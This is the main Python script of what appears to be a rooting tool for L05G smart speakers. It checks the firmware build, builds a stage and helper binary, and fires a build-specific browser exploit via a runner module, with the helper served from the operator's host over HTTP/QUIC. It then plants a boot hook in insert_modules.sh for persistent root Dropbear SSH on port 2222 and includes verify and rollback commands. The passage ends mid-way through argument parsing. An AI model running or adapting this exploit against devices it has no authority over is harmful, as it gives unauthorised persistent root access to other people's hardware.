#!/usr/bin/env python3
"""L05G wireless root SSH tool (software-only, persistent key-only Dropbear on port 2222).

Default state directory is outside the repository (~/.local/share/l05g-root, mode 0700).
Never factory-resets, never touches Wi-Fi configuration, never uses blank-password SSH.

Common usage:
  python3 l05g_root.py root --target-ip <SPEAKER_IP>
  python3 l05g_root.py verify --target-ip <SPEAKER_IP>
  python3 l05g_root.py shell --target-ip <SPEAKER_IP> -- id
  python3 l05g_root.py root --target-ip <SPEAKER_IP> --dry-run
  python3 l05g_root.py --rollback --target-ip <SPEAKER_IP>
"""
import argparse
import base64
import json
import os
import shutil
import socket
import subprocess
import sys
import time
import urllib.request
import uuid
from pathlib import Path

PKG_DIR = Path(__file__).resolve().parent
LIB_DIR = PKG_DIR / 'l05g_root_lib'
CSRC_DIR = PKG_DIR / 'csrc'
if str(LIB_DIR) not in sys.path:
    sys.path.insert(0, str(LIB_DIR))

import stage_gen  # stdlib-only module (start_ssh_script, make_stage)

HOOK_NEEDLE = b'/data/ssh/start_ssh.sh'
SUPPORTED_CAST_BUILD_REVISION = '1.52.272222'
SUPPORTED_BUILD_VERSION = '272222'
DEFAULT_STATE_DIR = str(Path.home() / '.local' / 'share' / 'l05g-root')


# ---------------------------------------------------------------------------
# Pure / offline-testable helpers (no sockets, no filesystem side effects)
# ---------------------------------------------------------------------------

def check_firmware_build(eureka_info, allow_untested=False):
    """Preflight guard: refuses untested cast_build_revision unless explicitly allowed.

    Pure function on a parsed dict (no network). Raises RuntimeError on refusal.
    """
    if not isinstance(eureka_info, dict):
        raise RuntimeError('Invalid eureka_info payload (expected JSON dict).')
    rev = eureka_info.get('cast_build_revision')
    bver = eureka_info.get('build_version')
    if rev != SUPPORTED_CAST_BUILD_REVISION and not allow_untested:
        raise RuntimeError(
            'Unsupported cast_build_revision=%r (build_version=%r); verified build is %s (build_version %s). '
            'Offsets/gadgets are build-specific and would crash the browser on another build. '
            'Re-run with --allow-untested-build only if you accept that risk.'
            % (rev, bver, SUPPORTED_CAST_BUILD_REVISION, SUPPORTED_BUILD_VERSION))
    return rev, bver


def filter_hook_lines(im_bytes):
    """Removes ONLY our hook lines from insert_modules.sh, preserving other edits/newlines."""
    return b'\n'.join(l for l in im_bytes.split(b'\n') if HOOK_NEEDLE not in l)


def cast_uuid_from_eureka(eureka_info):
    raw = str(eureka_info.get('ssdp_udn') or '').replace('uuid:', '').strip()
    try:
        return uuid.UUID(raw)
    except Exception:
        return uuid.UUID(int=0)


# ---------------------------------------------------------------------------
# SSH and local helpers
# ---------------------------------------------------------------------------

def tcp_open(host, port, timeout=1.5):
    try:
        sk = socket.create_connection((host, int(port)), timeout=timeout)
        sk.close()
        return True
    except Exception:
        return False


def ssh_args(target_ip, ssh_port, key, batch=True):
    a = [
        'ssh', '-i', str(key),
        '-o', 'IdentitiesOnly=yes',
        '-o', 'StrictHostKeyChecking=no',
        '-o', 'UserKnownHostsFile=/dev/null',
    ]
    if batch:
        a += ['-o', 'BatchMode=yes']
    a += ['-o', 'ConnectTimeout=5', '-p', str(int(ssh_port)), 'root@' + target_ip]
    return a


def ssh_run(target_ip, ssh_port, key, cmd, timeout=20, input_bytes=None):
    try:
        return subprocess.run(
            ssh_args(target_ip, ssh_port, key, batch=True) + [cmd],
            input=input_bytes, capture_output=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return subprocess.CompletedProcess(args=cmd, returncode=124, stdout=b'', stderr=b'ssh timeout')


def root_ssh_for_stage(target_ip, ssh_port, key, ts_str):
    """True only when OUR stage2 for this specific run `ts_str` completed and SSH gives uid=0."""
    if not tcp_open(target_ip, ssh_port, 1.0):
        return False
    try:
        r = ssh_run(target_ip, ssh_port, key,
                    'cat /data/ssh/.install_done 2>/dev/null; id', timeout=10)
        if r.returncode != 0 or b'uid=0' not in r.stdout:
            return False
        lines = [l.strip() for l in r.stdout.decode('latin1', 'replace').splitlines() if l.strip()]
        return bool(lines) and lines[0] == str(ts_str)
    except Exception:
        return False


def root_ssh_ok(target_ip, ssh_port, key):
    if not tcp_open(target_ip, ssh_port, 1.5):
        return False
    try:
        r = ssh_run(target_ip, ssh_port, key, 'id', timeout=10)
        return r.returncode == 0 and b'uid=0' in r.stdout
    except Exception:
        return False


def none_auth_rejected(target_ip, ssh_port, key):
    """Verifies that SSH 'none' (unauthenticated) login is rejected. Returns True if rejected."""
    a = [
        'ssh', '-i', str(key), '-o', 'IdentitiesOnly=yes',
        '-o', 'PreferredAuthentications=none',
        '-o', 'PubkeyAuthentication=no',
        '-o', 'PasswordAuthentication=no',
        '-o', 'KbdInteractiveAuthentication=no',
        '-o', 'BatchMode=yes',
        '-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=/dev/null',
        '-o', 'ConnectTimeout=5', '-p', str(int(ssh_port)), 'root@' + target_ip, 'id',
    ]
    try:
        r = subprocess.run(a, capture_output=True, timeout=15)
        return (r.returncode != 0) and (b'uid=0' not in r.stdout)
    except Exception:
        return False


def ensure_client_key(state_dir):
    state_dir = Path(state_dir)
    state_dir.mkdir(parents=True, exist_ok=True)
    os.chmod(state_dir, 0o700)
    priv = state_dir / 'id_ecdsa'
    pub = state_dir / 'id_ecdsa.pub'
    if not priv.exists() or not pub.exists():
        subprocess.run(['ssh-keygen', '-t', 'ecdsa', '-b', '256', '-N', '', '-f', str(priv)],
                       check=True, capture_output=True, timeout=30)
    os.chmod(priv, 0o600)
    os.chmod(pub, 0o600)
    return priv, pub


def ensure_quic_cert(state_dir):
    """Generates a fresh per-state-dir self-signed P-256 cert for the local QUIC test server."""
    cert = Path(state_dir) / 'qt_cert.pem'
    qkey = Path(state_dir) / 'qt_key.pem'
    if not cert.exists() or not qkey.exists():
        openssl_bin = shutil.which('openssl')
        if openssl_bin:
            subprocess.run([
                openssl_bin, 'req', '-x509', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:prime256v1',
                '-keyout', str(qkey), '-out', str(cert), '-days', '2', '-nodes', '-subj', '/CN=l05g-quic',
            ], check=True, capture_output=True, timeout=30)
        else:
            # Fallback using cryptography package (from requirements.txt)
            try:
                from cryptography import x509
                from cryptography.x509.oid import NameOID
                from cryptography.hazmat.primitives import hashes, serialization
                from cryptography.hazmat.primitives.asymmetric import ec
                import datetime
            except ImportError as e:
                raise RuntimeError('Neither openssl binary nor python cryptography available to create QUIC cert: %s' % e)
            pk = ec.generate_private_key(ec.SECP256R1())
            subj = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, 'l05g-quic')])
            now = datetime.datetime.now(datetime.timezone.utc)
            crt = (x509.CertificateBuilder().subject_name(subj).issuer_name(subj).public_key(pk.public_key())
                   .serial_number(x509.random_serial_number()).not_valid_before(now - datetime.timedelta(minutes=1))
                   .not_valid_after(now + datetime.timedelta(days=2)).sign(pk, hashes.SHA256()))
            qkey.write_bytes(pk.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL,
                                             serialization.NoEncryption()))
            cert.write_bytes(crt.public_bytes(serialization.Encoding.PEM))
    os.chmod(qkey, 0o600)
    os.chmod(cert, 0o600)
    return cert, qkey


def udp_local_ip_for(target_ip):
    """Finds local source IP for reaching target via UDP connect (sends zero packets)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target_ip, 8009))
        return s.getsockname()[0]
    finally:
        s.close()


def pick_free_tcp_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(('0.0.0.0', 0))
        return s.getsockname()[1]
    finally:
        s.close()


def pick_free_udp_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.bind(('0.0.0.0', 0))
        return s.getsockname()[1]
    finally:
        s.close()


def fetch_eureka_info(target_ip, timeout=5.0):
    url = 'http://%s:8008/setup/eureka_info' % target_ip
    with urllib.request.urlopen(url, timeout=timeout) as r:
        return json.loads(r.read().decode('utf-8', 'replace'))


def wait_for_browser_ports(target_ip, timeout=90.0):
    t0 = time.time()
    while time.time() - t0 < timeout:
        if tcp_open(target_ip, 8008, 1.5) and tcp_open(target_ip, 8009, 1.5):
            return True
        time.sleep(1.5)
    return False


def setup_optional_lib_paths(deps_dir):
    """Adds LIB_DIR and (optionally) user-supplied third-party package dirs to sys.path."""
    lib_s = str(LIB_DIR)
    if lib_s not in sys.path:
        sys.path.insert(0, lib_s)
    if deps_dir:
        import glob
        d = str(Path(deps_dir).expanduser())
        for sub in ('aio_qt_1_1_0',):
            p = os.path.join(d, sub)
            if os.path.isdir(p) and p not in sys.path:
                sys.path.insert(0, p)
        for pat in (os.path.join(d, 'venv*', 'lib', 'python*', 'site-packages'),):
            for p in sorted(glob.glob(pat)):
                if p not in sys.path:
                    sys.path.insert(0, p)
    # Helpful lazy check: fail with pip install instructions if aioquic/pychromecast missing.
    try:
        import aioquic  # noqa: F401
        from aioquic.quic.configuration import QuicProtocolVersion
        assert hasattr(QuicProtocolVersion, 'DRAFT_29'), 'aioquic lacks DRAFT_29'
    except Exception as e:
        raise RuntimeError('aioquic 1.1.0 (DRAFT_29) not available; run: pip install -r %s (%s)'
                           % (PKG_DIR / 'requirements.txt', e))
    try:
        import pychromecast  # noqa: F401
    except Exception as e:
        raise RuntimeError('pychromecast not available; run: pip install -r %s (%s)'
                           % (PKG_DIR / 'requirements.txt', e))


# ---------------------------------------------------------------------------
# Subcommands
# ---------------------------------------------------------------------------

def clean_own_temp_files(target_ip, ssh_port, key, ts_str):
    tsc = str(ts_str)
    cmd = ('rm -f /data/chrome/tmp/.hr /data/chrome/tmp/.ds%s /data/chrome/tmp/.ds%s.txt ' % (tsc, tsc) +
            '  /data/chrome/tmp/.ds%s.txt.tmp /data/chrome/tmp/.s%s.sh' % (tsc, tsc))
    try:
        ssh_run(target_ip, ssh_port, key, cmd, timeout=15)
    except Exception:
        pass


def cmd_verify(args):
    key = Path(args.key).expanduser().resolve() if args.key else ensure_client_key(Path(args.state_dir))[0]
    target, ssh_port = args.target_ip, args.ssh_port
    ok_tcp = tcp_open(target, ssh_port, 2.0)
    print('verify tcp %s:%d open: %s' % (target, ssh_port, ok_tcp))
    if not ok_tcp:
        return False

    # Uses only remote cat/ls/grep/tr and shell builtins (no '[' or 'test' dependency).
    port_pat = '*-p\\ %d*' % int(ssh_port)
    script = (
        'echo ===SEC0===; id; '
        'echo ===SEC1===; cat /data/ssh/.install_done 2>/dev/null; '
        'echo ===SEC2===; cat /system/usr/bin/insert_modules.sh; '
        'echo ===SEC3===; cat /etc/dhcpcd/adjust_resolv_conf_priority; '
        'echo ===SEC4===; cat /system.ro/etc/dhcpcd/adjust_resolv_conf_priority 2>/dev/null; '
        'echo ===SEC5===; ls -ln /etc/dhcpcd/adjust_resolv_conf_priority; '
        'echo ===SEC6===; /system/bin/md5sum /system/build.prop /system.ro/build.prop 2>/dev/null; '
        'echo ===SEC7===; '
        'for p in /proc/[0-9]*; do '
        '  n=${p#/proc/}; case "$n" in *[!0-9]*) continue;; esac; '
        '  IFS= read -r cm < "$p/comm" 2>/dev/null || continue; '
        '  case "$cm" in *sshd*|*dropbear*) c=$(tr "\\000" " " < "$p/cmdline" 2>/dev/null); '
        '  case "$c" in ' + port_pat + ') echo "PROC $n"; grep -E "^(PPid|Uid):" "$p/status";; esac;; esac; '
        'done'
    )
    r = ssh_run(target, ssh_port, key, script, timeout=25)
    if r.returncode != 0 or b'===SEC7===' not in r.stdout:
        print('verify ssh failed rc=%s' % r.returncode)
        return False

    parts = r.stdout.split(b'===')
    secmap = {}
    i = 1
    while i + 1 < len(parts):
        secmap[parts[i].decode('latin1')] = parts[i + 1]
        i += 2

    def sec_body(name):
        b = secmap.get(name, b'')
        return b[1:] if b.startswith(b'\n') else b

    id_b = sec_body('SEC0')
    id_ok = b'uid=0' in id_b
    marker_ok = bool(sec_body('SEC1').strip())
    hook_count = sec_body('SEC2').count(HOOK_NEEDLE)
    cmp_r = ssh_run(target, ssh_port, key,
                    'cat /etc/dhcpcd/adjust_resolv_conf_priority > /data/chrome/tmp/.v_cur; '
                    'cat /system.ro/etc/dhcpcd/adjust_resolv_conf_priority > /data/chrome/tmp/.v_ro; '
                    '/system/bin/md5sum /data/chrome/tmp/.v_cur /data/chrome/tmp/.v_ro; '
                    'rm -f /data/chrome/tmp/.v_cur /data/chrome/tmp/.v_ro', timeout=15)
    md5_lines = [l.split()[0] for l in cmp_r.stdout.decode('latin1').splitlines() if len(l.split()) >= 2]
    dhcp_identical = len(md5_lines) == 2 and md5_lines[0] == md5_lines[1] and md5_lines[0] != ''

    mode_ok = False
    ls_lines = [l for l in sec_body('SEC5').decode('utf-8', 'replace').splitlines() if l.strip()]
    if ls_lines:
        toks = ls_lines[0].split()
        if len(toks) >= 3:
            mode_ok = (toks[0] == '-rwx------' and toks[1] == '1013' and toks[2] == '1013')

    bp_md5 = [l.split()[0] for l in sec_body('SEC6').decode('utf-8', 'replace').splitlines() if len(l.split()) >= 2 and l.split()[0].isalnum()]
    build_prop_untouched = len(bp_md5) == 2 and bp_md5[0] == bp_md5[1] and bp_md5[0] != ''

    procs_raw = sec_body('SEC7').decode('utf-8', 'replace').strip()
    proc_info = []
    cur = None
    for line in procs_raw.splitlines():
        line = line.strip()
        if line.startswith('PROC '):
            cur = {'pid': line.split()[1], 'ppid': None, 'uid0': False}
            proc_info.append(cur)
        elif cur is not None and line.startswith('PPid:'):
            try:
                cur['ppid'] = int(line.split()[1])
            except Exception:
                pass
        elif cur is not None and line.startswith('Uid:'):
            vals = line.split()[1:]
            cur['uid0'] = bool(vals) and all(v == '0' for v in vals)

    all_procs_ok = bool(proc_info) and all(p['uid0'] and p['ppid'] is not None for p in proc_info)
    none_rej = none_auth_rejected(target, ssh_port, key)

    print('verify id: %s' % id_b.decode('utf-8', 'replace').strip())
    print('verify uid=0 key SSH login: %s' % id_ok)
    print('verify none-auth rejected: %s' % none_rej)
    print('verify .install_done marker: %s' % marker_ok)
    print('verify insert_modules.sh hook count: %d' % hook_count)
    print('verify dhcpcd script identical to /system.ro pristine (md5): %s' % dhcp_identical)
    print('verify dhcpcd mode/uid/gid (0700 1013:1013): %s' % mode_ok)
    print('verify /system/build.prop untouched: %s' % build_prop_untouched)
    print('verify sshd -p %d procs (pid/ppid/uid0): %s' % (ssh_port, [(p['pid'], p['ppid'], p['uid0']) for p in proc_info]))

    overall = bool(id_ok and none_rej and marker_ok and hook_count == 1 and dhcp_identical and mode_ok and build_prop_untouched and all_procs_ok)
    print('verify OVERALL: %s' % overall)
    return overall


def cmd_shell(args):
    key = Path(args.key).expanduser().resolve() if args.key else ensure_client_key(Path(args.state_dir))[0]
    cmd_list = list(args.cmd or [])
    if cmd_list and cmd_list[0] == '--':
        cmd_list = cmd_list[1:]
    a = ssh_args(args.target_ip, args.ssh_port, key, batch=bool(cmd_list))
    if cmd_list:
        a += [' '.join(cmd_list)]
    return subprocess.call(a)


def build_sshd_port_pids_shell(ssh_port, proc_root='/proc', out_var='PIDS'):
    """Shell lines setting out_var to PIDs of sshd/dropbear processes listening on ssh_port.

    Uses only shell builtins + 'cat' (NO tr, ps, grep, or '[' — none of which are needed
    and PATH on stock L05G is minimal). Works identically in BusyBox ash and dash:
      - comm (plain text) is read via builtin read and matched against *sshd*/*dropbear*
        (so /bin/sh scripts mentioning 'sshd -p ...' in their command string never match).
      - cmdline is read via $(cat ...) which strips NUL separators, joining '-p' and '2222'
        into '-p2222'; pattern *"-p<port>"*[!0-9]*|*"-p<port>" prevents 22220 prefix traps.
    """
    port = str(int(ssh_port))
    return [
        out_var + '=""',
        'for p in ' + proc_root.rstrip('/') + '/[0-9]*; do',
        '  cm=""',
        '  IFS= read -r cm < "$p/comm" 2>/dev/null || continue',
        '  case "$cm" in *sshd*|*dropbear*) ;; *) continue;; esac',
        '  c=$(cat "$p/cmdline" 2>/dev/null) || continue',
        '  case "$c" in *"-p' + port + '"*[!0-9]*|*"-p' + port + '") ' + out_var + '="$' + out_var + ' ${p##*/}";; esac',
        'done',
    ]


def build_rollback_final_script(ssh_port, pub_key_line='', proc_root='/proc', cleanup_files=True):
    """Single-session rollback script run as the LAST SSH session on our port.

    Order inside ONE script (never splits cleanup and kill across two SSH connections):
      1. Removes /data/ssh and our temp files, and /.ssh/authorized_keys ONLY if its
         content exactly equals our public key line (never deletes someone else's key).
      2. Prints verification markers (DSSH_GONE / RB_PREPARED) and syncs.
      3. Kills collected sshd PIDs with 'kill -9' LAST (killing our own session sshd
         drops this SSH connection after cleanup is already done and flushed).
    """
    port = int(ssh_port)
    pub = (pub_key_line or '').strip()
    lines = [
        '#!/bin/sh',
        'umask 077',
        'RBSCRIPT="$0"',
    ]
    lines += build_sshd_port_pids_shell(port, proc_root=proc_root, out_var='PIDS')
    if cleanup_files:
        lines += [
            'rm -rf /data/ssh',
            'rm -f /data/chrome/tmp/.hr /data/chrome/tmp/.ds*',
            # Only remove stage scripts whose names start with digits (.s<ts>.sh), never our script.
            'for f in /data/chrome/tmp/.s[0-9]*.sh; do case "$f" in *.sh) rm -f "$f";; esac; done',
        ]
        if pub and "'" not in pub:
            # Compare first line of /.ssh/authorized_keys literally via case (no '[' needed).
            lines += [
                'ak_line=""',
                'IFS= read -r ak_line < /.ssh/authorized_keys 2>/dev/null || true',
                'case "$ak_line" in "' + pub.replace('\\', '\\\\').replace('"', '\\"').replace('$', '\\$') + '") rm -f /.ssh/authorized_keys;; esac',
            ]
        lines += [
            'if ls /data/ssh >/dev/null 2>&1; then echo DSSH_STILL; else echo DSSH_GONE; fi',
        ]
    lines += [
        'rm -f "$RBSCRIPT"',
        'sync 2>/dev/null || true',
        'echo RB_PREPARED',
        'for n in $PIDS; do kill -9 "$n" 2>/dev/null || true; done',
        'exit 0',
    ]
    return '\n'.join(lines) + '\n'


def rollback_install(args):
    """Removes ONLY our hook lines, stops our sshd port processes, cleans our /data/ssh files.

    Never factory-resets, never touches Wi-Fi config, preserves other concurrent edits to
    insert_modules.sh, and only stops processes whose argv matches sshd + -p <ssh_port>.
    All file removal and daemon stop happen in ONE final SSH session so deleting
    /.ssh/authorized_keys can never lock out the subsequent kill connection.
    """
    target, ssh_port = args.target_ip, args.ssh_port
    key = Path(args.key).expanduser().resolve() if args.key else ensure_client_key(Path(args.state_dir))[0]
    if not root_ssh_ok(target, ssh_port, key):
        print('rollback: root SSH on %s:%d with this key is not available; NO changes made.' % (target, ssh_port))
        print('rollback: if an orphan sshd from an interrupted run holds the port, re-run root first (it replaces stale sshd via stage2).')
        return 1

    im_r = ssh_run(target, ssh_port, key, 'cat /system/usr/bin/insert_modules.sh')
    cur_im = im_r.stdout if im_r.returncode == 0 else b''
    if im_r.returncode != 0 or not cur_im:
        print('rollback: FAILED reading insert_modules.sh; aborting safely before changes.')
        return 1
    if HOOK_NEEDLE in cur_im:
        filtered = filter_hook_lines(cur_im)
        w = ssh_run(target, ssh_port, key,
                    'cat > /system/usr/bin/insert_modules.sh && chmod 0755 /system/usr/bin/insert_modules.sh && chown 0:0 /system/usr/bin/insert_modules.sh',
                    input_bytes=filtered)
        if w.returncode != 0:
            print('rollback: FAILED writing filtered insert_modules.sh; aborting before daemon stop so access stays up.')
            return 1
        chk = ssh_run(target, ssh_port, key, 'cat /system/usr/bin/insert_modules.sh')
        if chk.returncode != 0 or chk.stdout != filtered or HOOK_NEEDLE in chk.stdout:
            print('rollback: FAILED verifying insert_modules.sh content; aborting before daemon stop.')
            return 1
        print('rollback: insert_modules.sh restored by removing only hook lines (%d B -> %d B, other lines preserved, sha256=%s).'
              % (len(cur_im), len(filtered), __import__('hashlib').sha256(filtered).hexdigest()))

    pub_path = Path(str(key) + '.pub')
    pub_local = pub_path.read_text(errors='replace').strip() if pub_path.exists() else ''
    script = build_rollback_final_script(ssh_port, pub_key_line=pub_local)
    b64 = base64.b64encode(script.encode('ascii')).decode('ascii')
    rb_path = '/data/chrome/tmp/.l05g_rb_%d.sh' % os.getpid()
    # Write script to a file and execute with stdin </dev/null so kills never cut script input.
    cmd = ('echo ' + b64 + ' | /bin/base64 -d > ' + rb_path +
           ' && /bin/sh ' + rb_path + ' </dev/null')
    t_stop = time.time()
    try:
        r = ssh_run(target, ssh_port, key, cmd, timeout=20)
        if r.stdout:
            txt = r.stdout.decode('latin1', 'replace')
            for line in txt.splitlines():
                if line in ('DSSH_GONE', 'DSSH_STILL', 'RB_PREPARED'):
                    print('rollback remote: %s' % line)
    except Exception:
        pass
    stop_elapsed = time.time() - t_stop

    # Port must close and STAY closed (listener gone, not just our session dropped).
    closed = False
    t_w = time.time()
    while time.time() - t_w < 15.0:
        if not tcp_open(target, ssh_port, 1.0):
            time.sleep(1.5)
            if not tcp_open(target, ssh_port, 1.0) and not tcp_open(target, ssh_port, 1.0):
                closed = True
                break
        time.sleep(0.5)
    print('rollback: port %d closed and stayed closed: %s (stop script returned in %.1fs, checked over %.1fs window)'
          % (ssh_port, closed, stop_elapsed, time.time() - t_w))
    if not closed:
        print('rollback: FAILED — port %d still accepts TCP connections. Re-run root to take control cleanly.' % ssh_port)
        return 1
    print('rollback: done (only our hook line removed, our sshd stopped, /data/ssh removed; Wi-Fi config untouched).')
    return 0


def run_dry_run(args):
    """Pure local plan output: zero sockets, zero subprocess ssh, zero disk writes."""
    plan = {
        'dry_run': True,
        'target_ip': args.target_ip,
        'server_ip': args.server_ip or 'auto',
        'ssh_port': int(args.ssh_port),
        'state_dir': str(args.state_dir),
        'attempts': int(getattr(args, 'attempts', 1) or 1),
        'rollback': bool(getattr(args, 'rollback', False)) or getattr(args, 'subcmd', None) == 'uninstall',
        'supported_build_revision': SUPPORTED_CAST_BUILD_REVISION,
        'supported_build_version': SUPPORTED_BUILD_VERSION,
    }
    print(json.dumps(plan, sort_keys=True))
    return 0


def cmd_root(args):
    if getattr(args, 'rollback', False):
        if args.dry_run:
            return run_dry_run(args)
        return rollback_install(args)
    if args.dry_run:
        return run_dry_run(args)

    # Preflight firmware build check via eureka_info before touching exploit paths.
    if not args.skip_preflight:
        try:
            einfo = fetch_eureka_info(args.target_ip, timeout=5.0)
        except Exception as e:
            print('preflight: failed to fetch http://<target>:8008/setup/eureka_info (%s). '
                  'Check target IP / reachability, or pass --skip-preflight to bypass.' % str(e)[:140])
            return 2
        try:
            rev, bver = check_firmware_build(einfo, allow_untested=args.allow_untested_build)
            print('preflight OK: cast_build_revision=%s build_version=%s (tested=%s)' % (
                rev, bver, rev == SUPPORTED_CAST_BUILD_REVISION), flush=True)
        except RuntimeError as e:
            print('preflight REFUSED: %s' % e, flush=True)
            return 2
    else:
        einfo = {'ssdp_udn': ''}

    state_dir = Path(args.state_dir).expanduser().resolve()
    key = Path(args.key).expanduser().resolve() if args.key else ensure_client_key(state_dir)[0]
    ensure_client_key(state_dir)

    if not args.force and root_ssh_ok(args.target_ip, args.ssh_port, key):
        print('[root] Root SSH already active on %s:%d (use --force to re-exploit).' % (args.target_ip, args.ssh_port), flush=True)
        return 0 if cmd_verify(args) else 1

    # Live server parameters (auto-detect server_ip without sending packets; auto-pick free ports).
    server_ip = args.server_ip or udp_local_ip_for(args.target_ip)
    cert_pem, key_pem = ensure_quic_cert(state_dir)
    log_dir = state_dir / 'logs'
    log_dir.mkdir(parents=True, exist_ok=True)
    stats_path = state_dir / 'stats.jsonl'
    run_t0 = time.time()

    sys.path.insert(0, str(LIB_DIR))
    import stage_gen as _sg
    import helper_build
    import runner

    attempts = max(1, args.attempts)
    for att in range(1, attempts + 1):
        print('=== [root] Attempt %d/%d for %s ===' % (att, attempts, args.target_ip), flush=True)
        if not wait_for_browser_ports(args.target_ip, timeout=90.0):
            print('[root] Browser ports 8008/8009 not reachable before attempt %d; aborting.' % att, flush=True)
            break

        att_start = time.time()
        ts_str, meta, w_arg = _sg.make_stage(
            str(state_dir), last_ts_path=str(state_dir / 'last_ts.txt'),
            ssh_port=args.ssh_port, pub_key_filename='id_ecdsa.pub')
        elf, _hpath, hstatus = helper_build.compile_helper(
            str(CSRC_DIR), str(state_dir), ts_str, w_arg,
            cross_gcc=args.cross_gcc, helper_path=args.helper_path)
        uni_status = helper_build.test_helper_unicorn(elf, w_arg)
        print('[helper] %s, size=%d, Unicorn self-test=%s, ts=%s' % (hstatus, len(elf), uni_status, ts_str), flush=True)

        lab_port = args.lab_port or int(os.environ.get('L05G_LAB_PORT', '0') or 0) or pick_free_tcp_port()
        http_port = args.http_port or int(os.environ.get('L05G_HTTP_PORT', '0') or 0) or pick_free_tcp_port()
        quic_port = args.quic_port or int(os.environ.get('L05G_QUIC_PORT', '0') or 0) or pick_free_udp_port()

        setup_optional_lib_paths(args.deps_dir)

        cfg = {
            'target_ip': args.target_ip,
            'server_ip': server_ip,
            'ssh_port': args.ssh_port,
            'quic_port': quic_port,
            'http_port': http_port,
            'lab_port': lab_port,
            'cert_pem': str(cert_pem),
            'key_pem': str(key_pem),
            'helper_elf': elf,
            'cast_uuid': cast_uuid_from_eureka(einfo),
            'root_ssh_probe': lambda: root_ssh_for_stage(args.target_ip, args.ssh_port, key, ts_str),
        }
        log_path = log_dir / ('exploit_%s_ts%s_att%d.log' % (time.strftime('%Y%m%d_%H%M%S'), ts_str, att))

        orig_stdout = sys.stdout

        class Tee:
            def __init__(self, *fs):
                self.fs = fs

            def write(self, s):
                for f in self.fs:
                    try:
                        f.write(s)
                        f.flush()
                    except Exception:
                        pass

            def flush(self):
                for f in self.fs:
                    try:
                        f.flush()
                    except Exception:
                        pass

        rres = None
        with open(log_path, 'w', buffering=1) as lf:
            sys.stdout = Tee(orig_stdout, lf)
            try:
                rres = runner.run_exploit_once(cfg)
            finally:
                sys.stdout = orig_stdout
        print('[root] Attempt log: %s' % log_path, flush=True)

        t_after_rop = time.time()
        ssh_up = False
        t_ssh_ok = None
        while time.time() - t_after_rop < args.root_timeout:
            if root_ssh_for_stage(args.target_ip, args.ssh_port, key, ts_str):
                ssh_up = True
                t_ssh_ok = time.time()
                print('[root] Root SSH (uid=0) confirmed on %s:%d at t=%.2fs (helper.elf downloaded over HTTP).'
                      % (args.target_ip, args.ssh_port, t_ssh_ok - run_t0), flush=True)
                break
            time.sleep(2.0)

        timing = (rres or {}).get('timing', {})
        stat_rec = {
            'ts': ts_str,
            'attempts_in_this_cli_call': att,
            'success': bool(ssh_up),
            'attempt_wall_seconds': round((t_ssh_ok or time.time()) - att_start, 3),
            'attempt_rop_to_root_ssh_seconds': (round(t_ssh_ok - t_after_rop, 3) if t_ssh_ok else None),
            'attempt_start_to_root_ssh_seconds': (round(t_ssh_ok - timing['t_attempt_start'], 3)
                                                 if (t_ssh_ok and 't_attempt_start' in timing) else None),
            'attempt_start_to_helper_fetch_seconds': (round(timing['t_helper_http'] - timing['t_attempt_start'], 3)
                                                     if ('t_helper_http' in timing and 't_attempt_start' in timing) else None),
            'helper_rc': (rres or {}).get('helper_rc'),
            'ebCS_B': hex(rres['ebCS_B']) if rres and rres.get('ebCS_B') else None,
            'cli_total_seconds_so_far': round(time.time() - run_t0, 3),
        }
        try:
            with open(stats_path, 'a') as sf:
                sf.write(json.dumps(stat_rec) + '\n')
        except Exception:
            pass

        if ssh_up:
            clean_own_temp_files(args.target_ip, args.ssh_port, key, ts_str)
            if cmd_verify(args):
                print('[root] SUCCESS in attempt %d/%d. Total CLI wall time: %.1fs' % (
                    att, attempts, time.time() - run_t0), flush=True)
                return 0
            print('[root] uid=0 reached but verify reported warnings; re-checking after 3s...', flush=True)
            time.sleep(3.0)
            if cmd_verify(args):
                return 0
        print('[root] Attempt %d did not yield verified root SSH; browser ports before next try: 8008=%s 8009=%s' % (
            att, tcp_open(args.target_ip, 8008), tcp_open(args.target_ip, 8009)), flush=True)

    print('[root] FAILED to obtain verified root SSH within %d attempts.' % attempts, flush=True)
    return 1


def cmd_uninstall(args):
    if not (args.yes or args.rollback):
        print('uninstall requires --yes (or use --rollback).')
        return 2
    if args.dry_run:
        return run_dry_run(args)
    return rollback_install(args)


def cmd_prepare_stage(args):
    if args.dry_run:
        return run_dry_run(args)
    state_dir = Path(args.state_dir).expanduser().resolve()
    ensure_client_key(state_dir)
    import stage_gen as _sg
    import helper_build
    ts_str, _meta, w_arg = _sg.make_stage(
        str(state_dir), last_ts_path=str(state_dir / 'last_ts.txt'),
        ssh_port=args.ssh_port, pub_key_filename='id_ecdsa.pub')
    elf, hpath, status = helper_build.compile_helper(
        str(CSRC_DIR), str(state_dir), ts_str, w_arg, cross_gcc=args.cross_gcc, helper_path=args.helper_path)
    print('[prepare-stage] state_dir=%s ts=%s helper=%s size=%d (%s)' % (state_dir, ts_str, hpath, len(elf), status))
    return 0


def build_parser():
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument('--target-ip', dest='target_ip', default=None, help='Target speaker IPv4/IPv6 address (required for live actions).')
    common.add_argument('--server-ip', dest='server_ip', default=None,
                        help='This host IPv4 address reachable by speaker (default: auto via UDP route lookup, zero packets sent).')
    common.add_argument('--ssh-port', dest='ssh_port', type=int, default=2222, help='Dropbear root SSH port (default: 2222).')
    common.add_argument('--state-dir', dest='state_dir', default=os.environ.get('L05G_ROOT_STATE_DIR', DEFAULT_STATE_DIR),
                        help='Private state dir outside repo (default: ~/.local/share/l05g-root, mode 0700).')
    common.add_argument('--key', default=None, help='SSH private key path (default: <state-dir>/id_ecdsa).')
    common.add_argument('--deps-dir', dest='deps_dir', default=os.environ.get('L05G_DEPS_DIR', ''),
                        help='Optional extra directory containing third-party libs (not needed after pip install -r requirements.txt).')
    common.add_argument('--dry-run', dest='dry_run', action='store_true', help='Print planned action as JSON; zero network and zero writes.')
    common.add_argument('--rollback', dest='rollback', action='store_true',
